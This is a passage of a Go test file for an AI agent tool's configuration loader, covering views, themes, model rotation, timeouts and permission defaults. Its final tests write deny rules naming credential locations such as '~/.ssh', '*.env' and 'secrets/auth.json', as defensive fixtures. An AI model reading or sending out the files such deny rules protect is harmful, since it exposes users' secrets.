	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\ngrouping = \"notice, tool\"\n"); err != nil {
		t.Fatal(err)
	}

	if _, err := Load(path); err == nil {
		t.Fatal("expected a grouping that is not a list to be refused")
	}
}

func TestAGroupThatIsNotTextIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\ngrouping = [\"notice\", 3]\n"); err != nil {
		t.Fatal(err)
	}

	if _, err := Load(path); err == nil {
		t.Fatal("expected a group that is not text to be refused")
	}
}

func TestTheGroupingDefaultsToReasoningRunningOnFromTools(t *testing.T) {
	config, err := Load("")
	if err != nil {
		t.Fatal(err)
	}

	want, err := output.ParseGrouping(output.DefaultGroups)
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(config.Ui.Grouping, want) {
		t.Errorf("got grouping %+v, want %+v", config.Ui.Grouping, want)
	}
}

func TestAConfigWrittenBeforeTheGroupingExistedNeedsNoMigrating(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, fmt.Appendf(nil, "version = %d\n[ui]\ncurrency = \"GBP\"\n", Format), 0o600); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatalf("a config from before the setting existed was refused: %v", err)
	}

	want, err := output.ParseGrouping(output.DefaultGroups)
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(config.Ui.Grouping, want) {
		t.Errorf("got grouping %+v, want %+v", config.Ui.Grouping, want)
	}
	if reports := config.ListUnknownSettings(); len(reports) > 0 {
		t.Errorf("got %v", reports)
	}
}

func TestTheShippedModelDefaultsAreHighEffortWithoutFastMode(t *testing.T) {
	defaults := configFrom(t, "").Defaults.ForSelections()

	if defaults != (model.Defaults{Effort: "high"}) {
		t.Errorf("got %#v", defaults)
	}
}

func TestModelDefaultsMayBeConfigured(t *testing.T) {
	defaults := configFrom(t, `
		[default]
		effort = "low"
		fast = false
	`).Defaults.ForSelections()

	if defaults != (model.Defaults{Effort: "low"}) {
		t.Errorf("got %#v", defaults)
	}
}

func TestAnUnrecognisedDefaultEffortIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[default]\neffort = \"tremendous\"\n"); err != nil {
		t.Fatal(err)
	}

	if _, err := Load(path); err == nil || !strings.Contains(err.Error(), "effort must be one of") {
		t.Errorf("got %v", err)
	}
}

func TestCommandsStartTurnsByDefault(t *testing.T) {
	config := configFrom(t, "")
	if value, isSet := config.Experimental["command_starts_turn"]; !isSet || value != true {
		t.Errorf("got experimental toggles %v", config.Experimental)
	}
}

func TestMaximumRunningTasksDefaultsToTwentyAndCanBeChanged(t *testing.T) {
	defaults := configFrom(t, "")
	if value, isSet := defaults.Experimental["maximum_running_tasks"]; !isSet || value != int64(20) {
		t.Errorf("got experimental defaults %v", defaults.Experimental)
	}

	configured := configFrom(t, "[experimental]\nmaximum_running_tasks = 4\n")
	if configured.Experimental["maximum_running_tasks"] != int64(4) {
		t.Errorf("got experimental settings %v", configured.Experimental)
	}
}

func TestMaximumRunningTasksMustBePositive(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[experimental]\nmaximum_running_tasks = 0\n"); err != nil {
		t.Fatal(err)
	}
	if _, err := Load(path); err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.SettingMinimum, "experimental.maximum_running_tasks", 1, 0)) {
		t.Errorf("got %v", err)
	}
}

func TestEnterInterruptsDefaultsToOffAndCanBeEnabled(t *testing.T) {
	defaults := configFrom(t, "")
	if value, isSet := defaults.Experimental["enter_interrupts"]; !isSet || value != false {
		t.Errorf("got experimental defaults %v", defaults.Experimental)
	}

	enabled := configFrom(t, "[experimental]\nenter_interrupts = true\n")
	if enabled.Experimental["enter_interrupts"] != true {
		t.Errorf("got experimental toggles %v", enabled.Experimental)
	}
}

func TestAnExperimentalToggleNothingDeclaresIsReportedOnceAndNamesItsFile(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[experimental]\nretired_thing = true\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	reports := config.ListUnknownSettings()
	if len(reports) != 1 {
		t.Fatalf("got reports %v, want one", reports)
	}
	if !strings.Contains(reports[0], "experimental.retired_thing") ||
		!strings.Contains(reports[0], "does nothing") ||
		!strings.Contains(reports[0], filepath.Base(path)) {
		t.Errorf("got report %q", reports[0])
	}
}

func TestAnExperimentalToggleWrittenAsATableIsReportedOnlyAsItsOwnSetting(t *testing.T) {
	config := configFrom(t, `
		[experimental.grouping]
		rows = 3
	`)

	reports := config.ListUnknownSettings()
	if len(reports) != 1 {
		t.Fatalf("got reports %v, want one", reports)
	}
	if !strings.Contains(reports[0], "experimental.grouping") {
		t.Errorf("got report %q", reports[0])
	}
}

func TestPermissionsUseSafeDefaults(t *testing.T) {
	settings, err := Load(filepath.Join(t.TempDir(), "config.toml"))
	if err != nil {
		t.Fatal(err)
	}

	permissions, err := settings.BuildPermissions()
	if err != nil {
		t.Fatal(err)
	}

	if permissions.Network.Rule != permission.Ask || permissions.Fetch.Rule != permission.Ask {
		t.Errorf("got %+v, want the proxy and fetch to be asked about", permissions)
	}
	if permissions.Lookup.Rule != permission.Allow {
		t.Errorf("got lookup %q, want lookup allowed", permissions.Lookup)
	}
}

func TestAPermissionNobodyOffersIsRefusedWithItsKey(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[tool.lookup]\npermission = \"sometimes\"\n"); err != nil {
		t.Fatal(err)
	}

	settings, err := Load(path)
	if err == nil {
		_, err = settings.BuildPermissions()
	}
	if err == nil {
		t.Fatal("a permission nobody offers was accepted")
	}
	if !strings.Contains(err.Error(), "tool.lookup") || !strings.Contains(err.Error(), "permission") {
		t.Errorf("got %q, want it to name the setting", err)
	}
}

func TestAConfigNobodyCouldHaveWrittenIsRefusedRatherThanParsed(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	body := append([]byte("version = 14\nx = "), bytes.Repeat([]byte("["), readableBytes)...)
	if err := os.WriteFile(path, body, 0o600); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil {
		t.Fatal("a config larger than anybody writes was read")
	}
	if !strings.Contains(err.Error(), "256K") {
		t.Errorf("got %q, want it to say how much a config may hold", err)
	}
}

func TestAConfigOfTheLargestSizeSomebodyWritesIsStillRead(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	body := fmt.Appendf(nil, "version = %d\n[ui]\ncurrency = \"GBP\"\n", Format)
	body = append(body, bytes.Repeat([]byte("# padding\n"), (readableBytes-len(body))/10)...)
	if len(body) > readableBytes {
		t.Fatalf("the fixture is %d bytes, which is over the limit", len(body))
	}
	if err := os.WriteFile(path, body, 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if settings.Ui.Currency != "GBP" {
		t.Errorf("got currency %q", settings.Ui.Currency)
	}
}

func TestAConfigThatIsNotAnOrdinaryFileIsRefusedWithoutWaiting(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := unix.Mkfifo(path, 0o600); err != nil {
		t.Fatal(err)
	}

	read := make(chan error, 1)
	go func() {
		_, err := Load(path)
		read <- err
	}()

	select {
	case err := <-read:
		if err == nil {
			t.Fatal("a named pipe was read as a config")
		}
		if !strings.Contains(err.Error(), fmt.Sprintf(tr.NotNormalFile, tr.NamedPipeKind)) {
			t.Errorf("got %q, want it to say what the file is", err)
		}
	case <-time.After(10 * time.Second):
		t.Fatal("reading a named pipe as a config never finished")
	}
}

func TestAVersionInAnOverrideIsIgnoredBecauseAWorkspaceHasNoFormatOfItsOwn(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, "[ui]\ncurrency = \"GBP\"\n"); err != nil {
		t.Fatal(err)
	}
	overridePath := filepath.Join(directory, "oh.toml")
	body := fmt.Sprintf("version = %d\n[ui]\ncurrency = \"EUR\"\n", InitialFormat)
	if err := os.WriteFile(overridePath, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(
		Source{Path: globalPath},
		Source{Path: overridePath, IsOverride: true},
	)
	if err != nil {
		t.Fatalf("an override naming a version was refused: %v", err)
	}
	if settings.Ui.Currency != "EUR" {
		t.Errorf("got currency %q, want the override to have been applied", settings.Ui.Currency)
	}
	if settings.Version != Format {
		t.Errorf("got version %d, want the override to have left it at %d", settings.Version, Format)
	}
}

func TestAVersionFromANewerOhInAnOverrideIsIgnoredToo(t *testing.T) {
	path := filepath.Join(t.TempDir(), "oh.toml")
	body := fmt.Sprintf("version = %d\n", Format+1)
	if err := os.WriteFile(path, []byte(body), 0o600); err != nil {
		t.Fatal(err)
	}

	if _, err := LoadSources(Source{Path: path, IsOverride: true}); err != nil {
		t.Fatalf("an override naming a newer version was refused: %v", err)
	}
}

func TestTheBuiltInDefaultsAreThemselvesAConfigSomebodyMayWrite(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := os.WriteFile(path, []byte(defaultsTOML), 0o600); err != nil {
		t.Fatal(err)
	}

	written, err := Load(path)
	if err != nil {
		t.Fatalf("the built-in defaults are not a config anybody may write: %v", err)
	}

	built, err := Load("")
	if err != nil {
		t.Fatal(err)
	}
	if !reflect.DeepEqual(written.Ui, built.Ui) {
		t.Errorf("got ui %+v, want %+v", written.Ui, built.Ui)
	}
	if !reflect.DeepEqual(written.Defaults, built.Defaults) {
		t.Errorf("got defaults %+v, want %+v", written.Defaults, built.Defaults)
	}
	writtenPermissions, err := written.BuildPermissions()
	if err != nil {
		t.Fatal(err)
	}
	if builtPermissions, _ := built.BuildPermissions(); !reflect.DeepEqual(writtenPermissions, builtPermissions) {
		t.Errorf("got permissions %+v, want %+v", writtenPermissions, builtPermissions)
	}
}

func TestEveryPaletteIsWrittenUnderItsOwnTable(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.dark]
		accent = "#010101"

		[ui.theme.grey-dark]
		accent = "#020202"

		[ui.theme.grey-light]
		accent = "#030303"

		[ui.theme.light]
		accent = "#040404"
	`)

	for name, test := range map[string]struct {
		palette style.Palette
		want    style.Paint
	}{
		"dark":       {palette: config.Ui.Theme.Dark, want: "#010101"},
		"grey-dark":  {palette: config.Ui.Theme.GreyDark, want: "#020202"},
		"grey-light": {palette: config.Ui.Theme.GreyLight, want: "#030303"},
		"light":      {palette: config.Ui.Theme.Light, want: "#040404"},
	} {
		if test.palette.Accent != test.want {
			t.Errorf("got %s accent %q, want %q", name, test.palette.Accent, test.want)
		}
	}
}

func TestAColourWrittenForOnePaletteLeavesTheOthersAlone(t *testing.T) {
	config := configFrom(t, `
		[ui.theme.grey-light]
		accent = "#010203"
	`)

	defaults := style.GetDefaultTheme()
	if got := config.Ui.Theme.GreyLight.Accent; got != "#010203" {
		t.Errorf("got grey-light accent %q", got)
	}
	for name, test := range map[string]struct{ got, want style.Paint }{
		"dark":       {got: config.Ui.Theme.Dark.Accent, want: defaults.Dark.Accent},
		"grey-dark":  {got: config.Ui.Theme.GreyDark.Accent, want: defaults.GreyDark.Accent},
		"light":      {got: config.Ui.Theme.Light.Accent, want: defaults.Light.Accent},
		"grey-light": {got: config.Ui.Theme.GreyLight.Dim, want: defaults.GreyLight.Dim},
	} {
		if test.got != test.want {
			t.Errorf("got %s %q, want the default %q", name, test.got, test.want)
		}
	}
}

func TestAWorkspacePaletteColourOverridesTheGlobalOne(t *testing.T) {
	directory := t.TempDir()
	globalPath := filepath.Join(directory, "config.toml")
	if err := writeConfigFile(globalPath, "[ui.theme.light]\naccent = \"#040506\"\nuser_bg = \"#070809\"\n"); err != nil {
		t.Fatal(err)
	}
	localPath := filepath.Join(directory, "oh.toml")
	if err := os.WriteFile(localPath, []byte("[ui.theme.light]\naccent = \"#010203\"\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(Source{Path: globalPath}, Source{Path: localPath, IsOverride: true})
	if err != nil {
		t.Fatal(err)
	}
	if got := settings.Ui.Theme.Light.Accent; got != "#010203" {
		t.Errorf("got light accent %q, want the workspace's", got)
	}
	if got := settings.Ui.Theme.Light.UserBackground; got != "#070809" {
		t.Errorf("got light user %q, want the global one", got)
	}
}

func TestAColourWrittenStraightUnderTheThemeIsUnknown(t *testing.T) {
	config := configFrom(t, `
		[ui.theme]
		accent = "#010203"
	`)

	if got, want := config.Ui.Theme.Dark.Accent, style.GetDefaultTheme().Dark.Accent; got != want {
		t.Errorf("got dark accent %q, want the default %q", got, want)
	}
	if unknown := strings.Join(config.ListUnknownSettings(), "\n"); !strings.Contains(unknown, "ui.theme.accent") {
		t.Errorf("got unknown settings %q, want ui.theme.accent named", unknown)
	}
}

func TestAnAppearanceIsReadAndAMistakenOneIsRefused(t *testing.T) {
	if got := configFrom(t, "").Ui.Theme.Appearance; got != style.AutomaticAppearance {
		t.Errorf("got default appearance %q, want automatic", got)
	}
	if got := configFrom(t, "[ui.theme]\nappearance = \"grey-dark\"\n").Ui.Theme.Appearance; got != style.GreyDarkAppearance {
		t.Errorf("got appearance %q, want light", got)
	}

	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui.theme]\nappearance = \"sepia\"\n"); err != nil {
		t.Fatal(err)
	}
	if _, err := Load(path); err == nil || !strings.Contains(err.Error(), `"sepia" is not an appearance`) {
		t.Errorf("got %v, want the appearance refused", err)
	}
}

func TestASingleAgentModelIsTheWholeRotation(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[agent]\nmodel = \"  anthropic/one@high  \"\n"); err != nil {
		t.Fatal(err)
	}

	settings, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if got := settings.Agent.GetRotation(); !slices.Equal(got, []string{"anthropic/one@high"}) {
		t.Errorf("got rotation %q", got)
	}
	if got := settings.Agent.FormatSetting(); got != "agent.model" {
		t.Errorf("got setting %q", got)
	}
}

func TestAnAgentModelBesideARotationIsRefused(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[agent]\nmodel = \"anthropic/one\"\nround_robin = [\"anthropic/two\"]\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.SettingsInConflict, "agent.model", "agent.round_robin")) {
		t.Fatalf("got %v, want both settings refused", err)
	}
}

func TestAnOverrideChoosesTheAgentsModelWhicheverWayEitherIsWritten(t *testing.T) {
	for name, layers := range map[string]struct {
		global   string
		override string
		want     []string
		setting  string
	}{
		"a model over a rotation file": {
			global:   "[agent]\nround_robin = \"models.txt\"\n",
			override: "[agent]\nmodel = \"anthropic/local\"\n",
			want:     []string{"anthropic/local"},
			setting:  "agent.model",
		},
		"a rotation over a model": {
			global:   "[agent]\nmodel = \"anthropic/global\"\n",
			override: "[agent]\nround_robin = [\"anthropic/one\", \"anthropic/two\"]\n",
			want:     []string{"anthropic/one", "anthropic/two"},
			setting:  "agent.round_robin",
		},
	} {
		t.Run(name, func(t *testing.T) {
			directory := t.TempDir()
			if err := os.WriteFile(filepath.Join(directory, "models.txt"), []byte("anthropic/listed\n"), 0o600); err != nil {
				t.Fatal(err)
			}
			globalPath := filepath.Join(directory, "config.toml")
			if err := writeConfigFile(globalPath, layers.global); err != nil {
				t.Fatal(err)
			}
			overridePath := filepath.Join(directory, "oh.toml")
			if err := os.WriteFile(overridePath, []byte(layers.override), 0o600); err != nil {
				t.Fatal(err)
			}

			settings, err := LoadSources(Source{Path: globalPath}, Source{Path: overridePath, IsOverride: true})
			if err != nil {
				t.Fatal(err)
			}
			if got := settings.Agent.GetRotation(); !slices.Equal(got, layers.want) {
				t.Errorf("got rotation %q, want %q", got, layers.want)
			}
			if got := settings.Agent.FormatSetting(); got != layers.setting {
				t.Errorf("got setting %q, want %q", got, layers.setting)
			}
			if len(settings.Agent.rotationFile) != 0 {
				t.Errorf("still watching %v for a rotation nobody reads", settings.Agent.rotationFile)
			}
		})
	}
}

func TestARotationLeftInTheModelTableIsReportedAsUnknown(t *testing.T) {
	path := filepath.Join(t.TempDir(), "oh.toml")
	if err := os.WriteFile(path, []byte("[model]\nround_robin = [\"anthropic/one\"]\n"), 0o600); err != nil {
		t.Fatal(err)
	}

	settings, err := LoadSources(Source{Path: path, IsOverride: true})
	if err != nil {
		t.Fatal(err)
	}
	if got := strings.Join(settings.ListUnknownSettings(), "\n"); !strings.Contains(got, fmt.Sprintf(tr.UnknownSettingNames, "model")) {
		t.Errorf("got unknown settings %q, want model.round_robin among them", got)
	}
	if got := settings.Agent.GetRotation(); len(got) != 0 {
		t.Errorf("got rotation %q from a setting that no longer exists", got)
	}
}

func TestTheRemovedSubagentRotationIsReportedAsUnknown(t *testing.T) {
	for _, source := range []Source{{}, {IsOverride: true}} {
		for _, body := range []string{
			"round_robin = [\"anthropic/two\"]\n",
			"round_robin = \"missing.models\"\n",
		} {
			path := filepath.Join(t.TempDir(), "config.toml")
			if err := writeConfigFile(path, "[agent]\nmodel = \"anthropic/parent\"\n[subagent]\nconcurrency = 3\n"+body); err != nil {
				t.Fatal(err)
			}
			source.Path = path
			settings, err := LoadSources(source)
			if err != nil {
				t.Fatal(err)
			}
			if settings.Agent.Model != "anthropic/parent" || settings.Subagent.Concurrency != 3 {
				t.Fatalf("removed settings changed the agent or concurrency: %+v, %+v", settings.Agent, settings.Subagent)
			}
			warnings := strings.Join(settings.ListUnknownSettings(), "\n")
			if !strings.Contains(warnings, "subagent.round_robin") {
				t.Errorf("unknown settings %q did not name subagent.round_robin", warnings)
			}
			if _, settings := settings.collectRotationFiles(); len(settings) != 0 {
				t.Errorf("removed settings watched model files: %v", settings)
			}
		}
	}
}

func TestAGatedActionTakesItsApprovalTimeout(t *testing.T) {
	permissions, err := configFrom(t, `
		[tool.bash]
		proxy = { rule = "ask", timeout = "2m" }

		[tool.fetch]
		permission = "allow"
	`).BuildPermissions()
	if err != nil {
		t.Fatal(err)
	}
	if permissions.Network != (permission.Setting{Rule: permission.Ask, Timeout: 2 * time.Minute}) {
		t.Errorf("got network %+v, want ask with two minutes", permissions.Network)
	}
	if permissions.Fetch != (permission.Setting{Rule: permission.Allow}) {
		t.Errorf("got fetch %+v, want allow", permissions.Fetch)
	}

	for name, body := range map[string]string{
		"allowed with a timeout": "[tool.bash]\nproxy = { rule = \"allow\", timeout = \"2m\" }\n",
		"no rule":                "[tool.bash]\nproxy = { timeout = \"2m\" }\n",
		"empty":                  "[tool.bash]\nproxy = \"\"\n",
		"unknown key":            "[tool.bash]\nproxy = { rule = \"ask\", wait = \"2m\" }\n",
	} {
		t.Run(name, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config.toml")
			if err := writeConfigFile(path, body); err != nil {
				t.Fatal(err)
			}
			settings, err := Load(path)
			if err == nil {
				_, err = settings.BuildPermissions()
			}
			if err == nil {
				t.Errorf("%s was accepted", name)
			}
		})
	}
}

func TestResyncDefaultsToOneHourAndCanBeChanged(t *testing.T) {
	defaults := configFrom(t, "")
	if got := defaults.Agent.Resync.Duration; got != time.Hour {
		t.Errorf("got default notice threshold %s, want 1h", got)
	}
	configured := configFrom(t, "[agent]\nresync = \"30m\"\n")
	if got := configured.Agent.Resync.Duration; got != 30*time.Minute {
		t.Errorf("got notice threshold %s, want 30m", got)
	}
	disabled := configFrom(t, "[agent]\nresync = false\n")
	if got := disabled.Agent.Resync.Duration; got != 0 {
		t.Errorf("got disabled notice threshold %s, want off", got)
	}
}

func TestResyncRefusesInvalidSettings(t *testing.T) {
	for _, value := range []string{`true`, `""`, `"0s"`, `"-1h"`, `"tomorrow"`, `3600`} {
		t.Run(value, func(t *testing.T) {
			path := filepath.Join(t.TempDir(), "config.toml")
			text := fmt.Sprintf("version = %d\n[agent]\nresync = %s\n", Format, value)
			if err := os.WriteFile(path, []byte(text), 0o600); err != nil {
				t.Fatal(err)
			}
			_, err := Load(path)
			if err == nil || !strings.Contains(err.Error(), "agent.resync") || !strings.Contains(err.Error(), tr.DurationOrOffShape) {
				t.Errorf("got %v for %s, want a notice setting error", err, value)
			}
		})
	}
}

func TestUserCommandTimeoutDefaultsToTenMinutesAndCanBeChanged(t *testing.T) {
	defaults := configFrom(t, "")
	if got := defaults.Experimental["user_command_timeout"]; got != "10m" {
		t.Errorf("got default timeout %v", got)
	}
	configured := configFrom(t, "[experimental]\nuser_command_timeout = \"2m\"\n")
	if got := configured.Experimental["user_command_timeout"]; got != "2m" {
		t.Errorf("got configured timeout %v", got)
	}
}

func TestProviderTimeoutsDefaultToTenMinutesAndCanBeChanged(t *testing.T) {
	defaults := configFrom(t, "")
	configured := configFrom(t, "[experimental]\nresponse_timeout = \"2m\"\nstream_idle_timeout = \"3m\"\n")
	for setting, want := range map[string]string{"response_timeout": "2m", "stream_idle_timeout": "3m"} {
		if got := defaults.Experimental[setting]; got != "10m" {
			t.Errorf("default %s is %v", setting, got)
		}
		if got := configured.Experimental[setting]; got != want {
			t.Errorf("configured %s is %v", setting, got)
		}
	}
}

func TestSubagentDebounceDefaultsToFiveSecondsAndCanBeChanged(t *testing.T) {
	defaults := configFrom(t, "")
	if got := defaults.Experimental["subagent_debounce"]; got != "5s" {
		t.Errorf("got default debounce %v", got)
	}
	configured := configFrom(t, "[experimental]\nsubagent_debounce = \"250ms\"\n")
	if got := configured.Experimental["subagent_debounce"]; got != "250ms" {
		t.Errorf("got configured debounce %v", got)
	}
}

func TestBarPriorityBelongsToEachPlacement(t *testing.T) {
	layout := layoutFrom(t, `
		[bar.top]
		left = [{ segment = "active-model", priority = "important" }]
		center = [{ segment = "active-model", priority = "normal" }]
		right = [{ segment = "active-model" }]
	`)
	for _, position := range []segment.Position{segment.TopLeft, segment.TopCenter, segment.TopRight} {
		want := segment.Normal
		if position == segment.TopLeft {
			want = segment.Important
		}
		instance, ok := layout[position][0].(segment.Instance)
		if !ok {
			t.Fatalf("%s has no placement metadata", position)
		}
		if instance.Priority != want {
			t.Errorf("%s priority = %d, want %d", position, instance.Priority, want)
		}
	}
	for _, priority := range []string{"urgent", "", "IMPORTANT"} {
		_, err := brokenLayout(t, fmt.Sprintf(`[bar.top]
left = [{ segment = "active-model", priority = %q }]
`, priority))
		if err == nil || !strings.Contains(err.Error(), fmt.Sprintf(tr.PriorityChoice, "normal", "important")) {
			t.Errorf("priority %q: got %v", priority, err)
		}
	}
}

func namedView(t *testing.T, name string, parts ...string) output.View {
	t.Helper()

	view, err := output.NewView(name, parts)
	if err != nil {
		t.Fatal(err)
	}

	return view
}

func TestTheViewsAreReadAsWrittenInOrder(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	body := "[[ui.view]]\nname = \"calls\"\nshow = [\"user\", \"answer\", \"tool\"]\n\n[[ui.view]]\nname = \"everything\"\n"
	if err := writeConfigFile(path, body); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	want := output.Views{namedView(t, "calls", "user", "answer", "tool"), output.BuildFullView("everything")}
	if !reflect.DeepEqual(config.Ui.Views, want) {
		t.Errorf("got views %+v, want %+v", config.Ui.Views, want)
	}
	if reports := config.ListUnknownSettings(); len(reports) > 0 {
		t.Errorf("got unknown settings %v", reports)
	}
}

func TestTheViewsAreWrittenInline(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\nview = [{ name = \"answers\", show = [\"answer\"] }]\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	if want := (output.Views{namedView(t, "answers", "answer")}); !reflect.DeepEqual(config.Ui.Views, want) {
		t.Errorf("got views %+v, want %+v", config.Ui.Views, want)
	}
}

func TestAnUnknownViewPartIsRefusedWithTheNamesItWants(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[[ui.view]]\nname = \"calls\"\nshow = [\"user\", \"tools\"]\n"); err != nil {
		t.Fatal(err)
	}

	_, err := Load(path)
	if err == nil {
		t.Fatal("expected an unknown part to be refused")
	}
	for _, name := range []string{"calls", "tools", "subagent", "failure"} {
		if !strings.Contains(err.Error(), name) {
			t.Errorf("expected %q to be named, got %v", name, err)
		}
	}
}

func TestAMalformedViewIsRefused(t *testing.T) {
	for name, body := range map[string]string{
		"not a list":          "[ui]\nview = \"compact\"\n",
		"two defaults":        "[[ui.view]]\nname = \"a\"\ndefault = true\n[[ui.view]]\nname = \"b\"\ndefault = true\n",
		"a default of text":   "[[ui.view]]\nname = \"a\"\ndefault = \"yes\"\n",
		"an entry of text":    "[ui]\nview = [\"compact\"]\n",
		"no name":             "[[ui.view]]\nshow = [\"user\"]\n",
		"an empty name":       "[[ui.view]]\nname = \"\"\n",
		"a repeated name":     "[[ui.view]]\nname = \"a\"\n[[ui.view]]\nname = \"a\"\n",
		"an unknown key":      "[[ui.view]]\nname = \"a\"\nhide = [\"tool\"]\n",
		"a show of text":      "[[ui.view]]\nname = \"a\"\nshow = \"user\"\n",
		"a part of a number":  "[[ui.view]]\nname = \"a\"\nshow = [\"user\", 3]\n",
		"a repeated part":     "[[ui.view]]\nname = \"a\"\nshow = [\"user\", \"user\"]\n",
		"an icon of a number": "[[ui.view]]\nname = \"a\"\nicon = 3\n",
	} {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := writeConfigFile(path, body); err != nil {
			t.Fatal(err)
		}

		if _, err := Load(path); err == nil {
			t.Errorf("expected %s to be refused", name)
		}
	}
}

func TestAViewIsMarkedAsTheDefault(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[[ui.view]]\nname = \"a\"\n[[ui.view]]\nname = \"b\"\ndefault = true\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	if got := []bool{config.Ui.Views[0].IsDefault(), config.Ui.Views[1].IsDefault()}; !reflect.DeepEqual(got, []bool{false, true}) {
		t.Errorf("got default flags %v, want only the second set", got)
	}
}

func TestAnEmptyListOfViewsLeavesOnlyTheBuiltInView(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[ui]\nview = []\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	if len(config.Ui.Views) != 0 {
		t.Errorf("got views %+v, want none", config.Ui.Views)
	}
}

func TestTheViewsDefaultToEverythingButReasoningThenFull(t *testing.T) {
	config, err := Load("")
	if err != nil {
		t.Fatal(err)
	}

	type shape struct {
		name      string
		icon      string
		isDefault bool
		view      output.View
	}
	want := []shape{
		{name: "default", icon: "🙈", isDefault: true, view: namedView(t, "default", "user", "answer", "tool", "task", "subagent", "command", "notice", "failure")},
		{name: "full", icon: "👀", view: output.BuildFullView("full")},
	}
	if len(config.Ui.Views) != len(want) {
		t.Fatalf("got views %+v, want %d of them", config.Ui.Views, len(want))
	}
	for index, view := range config.Ui.Views {
		if view.Name != want[index].name || view.GetIcon() != want[index].icon || view.IsDefault() != want[index].isDefault ||
			!view.ShowsTheSameAs(want[index].view) {
			t.Errorf("got view %+v, want %+v", view, want[index])
		}
	}
}

func TestAViewNamedFullIsWrittenLikeAnyOther(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[[ui.view]]\nname = \"compact\"\nshow = [\"user\"]\n[[ui.view]]\nname = \"full\"\nicon = \"📖\"\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	if len(config.Ui.Views) != 2 || config.Ui.Views[1].Name != "full" || !config.Ui.Views[1].ShowsEverything() {
		t.Errorf("got views %+v, want compact then a full view that shows everything", config.Ui.Views)
	}
}

func TestAViewTakesAnIcon(t *testing.T) {
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[[ui.view]]\nname = \"calls\"\nicon = \"📞\"\nshow = [\"user\", \"tool\"]\n"); err != nil {
		t.Fatal(err)
	}

	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}

	if got := config.Ui.Views[0].GetIcon(); got != "📞" {
		t.Errorf("got icon %q, want the one written", got)
	}
	if reports := config.ListUnknownSettings(); len(reports) > 0 {
		t.Errorf("got unknown settings %v", reports)
	}
}

func TestADenyNamePatternIsRefused(t *testing.T) {
	for _, entry := range []string{"*.env", ".ssh", "secrets/auth.json"} {
		path := filepath.Join(t.TempDir(), "config.toml")
		if err := writeConfigFile(path, "[grant]\ndeny = [\""+entry+"\"]\n"); err != nil {
			t.Fatal(err)
		}
		if _, err := Load(path); err == nil || !strings.Contains(err.Error(), "name patterns are no longer supported") {
			t.Errorf("%q gave %v, want a refusal", entry, err)
		}
	}
}

func TestADenyPathMayStartAtHome(t *testing.T) {
	home := t.TempDir()
	t.Setenv("HOME", home)
	path := filepath.Join(t.TempDir(), "config.toml")
	if err := writeConfigFile(path, "[grant]\ndeny = [\"~/.ssh\", \"~/.ssh\"]\n"); err != nil {
		t.Fatal(err)
	}
	config, err := Load(path)
	if err != nil {
		t.Fatal(err)
	}
	if want := []string{filepath.Join(home, ".ssh")}; !slices.Equal(config.Grants.Deny, want) {
		t.Errorf("got %q, want %q", config.Grants.Deny, want)
	}
}
